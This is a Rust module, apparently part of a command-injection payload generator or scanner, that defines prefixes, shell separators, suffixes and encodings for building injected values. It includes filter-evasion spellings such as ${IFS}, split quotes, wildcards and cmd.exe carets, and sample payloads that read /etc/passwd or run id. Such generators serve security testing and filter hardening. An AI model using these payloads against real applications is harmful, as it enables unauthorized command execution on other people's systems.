//! The dimensions a command injection is built from: what the value held before the
//! injected command (`Prefix`), the separator that ends the application's command and
//! starts the attacker's (`Sep`), how the command line is spelt to get past a filter
//! (`Evasion`), what follows it (`Suffix`), and how the client encodes it (`Enc`).

/// What the value holds before the injected command: nothing (the whole value is the
/// injection), the word the field is for (an address, a host name, a number), or that
/// word and the quote that closes the application's quoted argument (`ping '$host'`).
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Prefix {
    Nothing,
    Address,
    Host,
    Number,
    Quote,
    DoubleQuote,
}

pub(crate) const PREFIXES: [Prefix; 6] = [
    Prefix::Nothing,
    Prefix::Address,
    Prefix::Host,
    Prefix::Number,
    Prefix::Quote,
    Prefix::DoubleQuote,
];

impl Prefix {
    pub(crate) fn write(self) -> &'static str {
        match self {
            Prefix::Nothing => "",
            Prefix::Address => "127.0.0.1",
            Prefix::Host => "example.com",
            Prefix::Number => "42",
            Prefix::Quote => "127.0.0.1'",
            Prefix::DoubleQuote => "127.0.0.1\"",
        }
    }

    /// The quote the application puts after the value, which the injection must leave
    /// balanced (`127.0.0.1';id;'` runs `'127.0.0.1';id;''`).
    pub(crate) fn quote(self) -> &'static str {
        match self {
            Prefix::Quote => "'",
            Prefix::DoubleQuote => "\"",
            _ => "",
        }
    }
}

/// Where the shell (or `cmd.exe`) starts the injected command.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Sep {
    Semi,
    SemiSpace,
    Pipe,
    PipeSpace,
    Or,
    Amp,
    AmpAmp,
    Newline,
    CrLf,
    Backticks,
    Substitution,
}

pub(crate) const SEPS: [Sep; 11] = [
    Sep::Semi,
    Sep::SemiSpace,
    Sep::Pipe,
    Sep::PipeSpace,
    Sep::Or,
    Sep::Amp,
    Sep::AmpAmp,
    Sep::Newline,
    Sep::CrLf,
    Sep::Backticks,
    Sep::Substitution,
];

impl Sep {
    /// `line` where this separator starts it.
    pub(crate) fn wrap(self, line: &str) -> String {
        match self {
            Sep::Semi => format!(";{line}"),
            Sep::SemiSpace => format!("; {line}"),
            Sep::Pipe => format!("|{line}"),
            Sep::PipeSpace => format!(" | {line}"),
            Sep::Or => format!("||{line}"),
            Sep::Amp => format!("&{line}"),
            Sep::AmpAmp => format!(" && {line}"),
            Sep::Newline => format!("\n{line}"),
            Sep::CrLf => format!("\r\n{line}"),
            Sep::Backticks => format!("`{line}`"),
            Sep::Substitution => format!("$({line})"),
        }
    }

    /// Whether the separator starts a command in `cmd.exe` and PowerShell as well (`&`,
    /// `|`, `&&`, `||`, and `;` in PowerShell); substitutions and line breaks are a
    /// Unix shell's.
    pub(crate) fn windows(self) -> bool {
        matches!(
            self,
            Sep::Semi
                | Sep::SemiSpace
                | Sep::Pipe
                | Sep::PipeSpace
                | Sep::Or
                | Sep::Amp
                | Sep::AmpAmp
        )
    }
}

/// How the command line is spelt to get past a filter that looks for the plain names.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Evasion {
    Plain,
    /// `cat${IFS}/etc/passwd`
    Ifs,
    /// a tab for every space
    Tab,
    /// `w''hoami`
    EmptyQuotes,
    /// `w\hoami`
    Backslash,
    /// `w$@hoami`
    DollarAt,
    /// `/usr/bin/w????i`
    Wildcard,
    /// `/usr/bin/whoami`
    AbsolutePath,
    /// `w^h^o^a^m^i` (cmd.exe)
    Caret,
    /// `WHOAMI` (cmd.exe does not care for case)
    Upper,
}

pub(crate) const EVASIONS: [Evasion; 10] = [
    Evasion::Plain,
    Evasion::Ifs,
    Evasion::Tab,
    Evasion::EmptyQuotes,
    Evasion::Backslash,
    Evasion::DollarAt,
    Evasion::Wildcard,
    Evasion::AbsolutePath,
    Evasion::Caret,
    Evasion::Upper,
];

impl Evasion {
    /// Whether the evasion works for a Unix command line (`windows` false) or a Windows
    /// one.
    pub(crate) fn applies(self, windows: bool) -> bool {
        match self {
            Evasion::Plain | Evasion::Tab => true,
            Evasion::Caret | Evasion::Upper => windows,
            _ => !windows,
        }
    }

    /// `line` (its command word first) spelt so.
    pub(crate) fn write(self, line: &str) -> String {
        let (word, args) = line.split_once(' ').unwrap_or((line, ""));
        let rest = if args.is_empty() {
            String::new()
        } else {
            format!(" {args}")
        };
        // `/bin/sh`: the directory stays, the name is what is spelt
        let (dir, name) = match word.rfind('/') {
            Some(i) => word.split_at(i + 1),
            None => ("", word),
        };
        let split = |glue: &str| {
            let mut c = name.chars();
            let first = c.next().map(String::from).unwrap_or_default();
            format!("{dir}{first}{glue}{}{rest}", c.as_str())
        };
        let bin = if dir.is_empty() { "/usr/bin/" } else { dir };
        match self {
            Evasion::Plain => line.to_string(),
            Evasion::Ifs => line.replace(' ', "${IFS}"),
            Evasion::Tab => line.replace(' ', "\t"),
            Evasion::EmptyQuotes => split("''"),
            Evasion::Backslash => split("\\"),
            Evasion::DollarAt => split("$@"),
            Evasion::Wildcard => {
                let b = name.as_bytes();
                let glob: String = b
                    .iter()
                    .enumerate()
                    .map(|(i, &c)| {
                        if i == 0 || (i == b.len() - 1 && b.len() > 2) {
                            c as char
                        } else {
                            '?'
                        }
                    })
                    .collect();
                format!("{bin}{glob}{rest}")
            }
            Evasion::AbsolutePath => format!("{bin}{name}{rest}"),
            Evasion::Caret => {
                let carets: Vec<String> = name.chars().map(String::from).collect();
                format!("{dir}{}{rest}", carets.join("^"))
            }
            Evasion::Upper => line.to_uppercase(),
        }
    }
}

/// What follows the injected command: nothing, a comment that hides the rest of the
/// application's command line, another separator, or `&` to run it in the background.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Suffix {
    End,
    Comment,
    Separator,
    Background,
}

pub(crate) const SUFFIXES: [Suffix; 4] = [
    Suffix::End,
    Suffix::Comment,
    Suffix::Separator,
    Suffix::Background,
];

impl Suffix {
    /// Whether a Windows command line ends so (`#` is no comment in `cmd.exe`).
    pub(crate) fn applies(self, windows: bool) -> bool {
        !(windows && self == Suffix::Comment)
    }

    /// The suffix, with the quote that balances the application's closing quote.
    pub(crate) fn write(self, quote: &str, windows: bool) -> String {
        match self {
            Suffix::End => quote.to_string(),
            Suffix::Comment => " #".to_string(),
            Suffix::Separator if windows => format!("&{quote}"),
            Suffix::Separator => format!(";{quote}"),
            Suffix::Background => format!(" &{quote}"),
        }
    }
}

/// How the client encodes the value on the wire: as a browser or HTTP library does for
/// the location, every byte percent-encoded (`\u` escapes in JSON), twice, or with `+`
/// for a space in a query string.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Enc {
    Client,
    Full,
    Double,
    Plus,
}

pub(crate) const ENCS: [Enc; 4] = [Enc::Client, Enc::Full, Enc::Double, Enc::Plus];
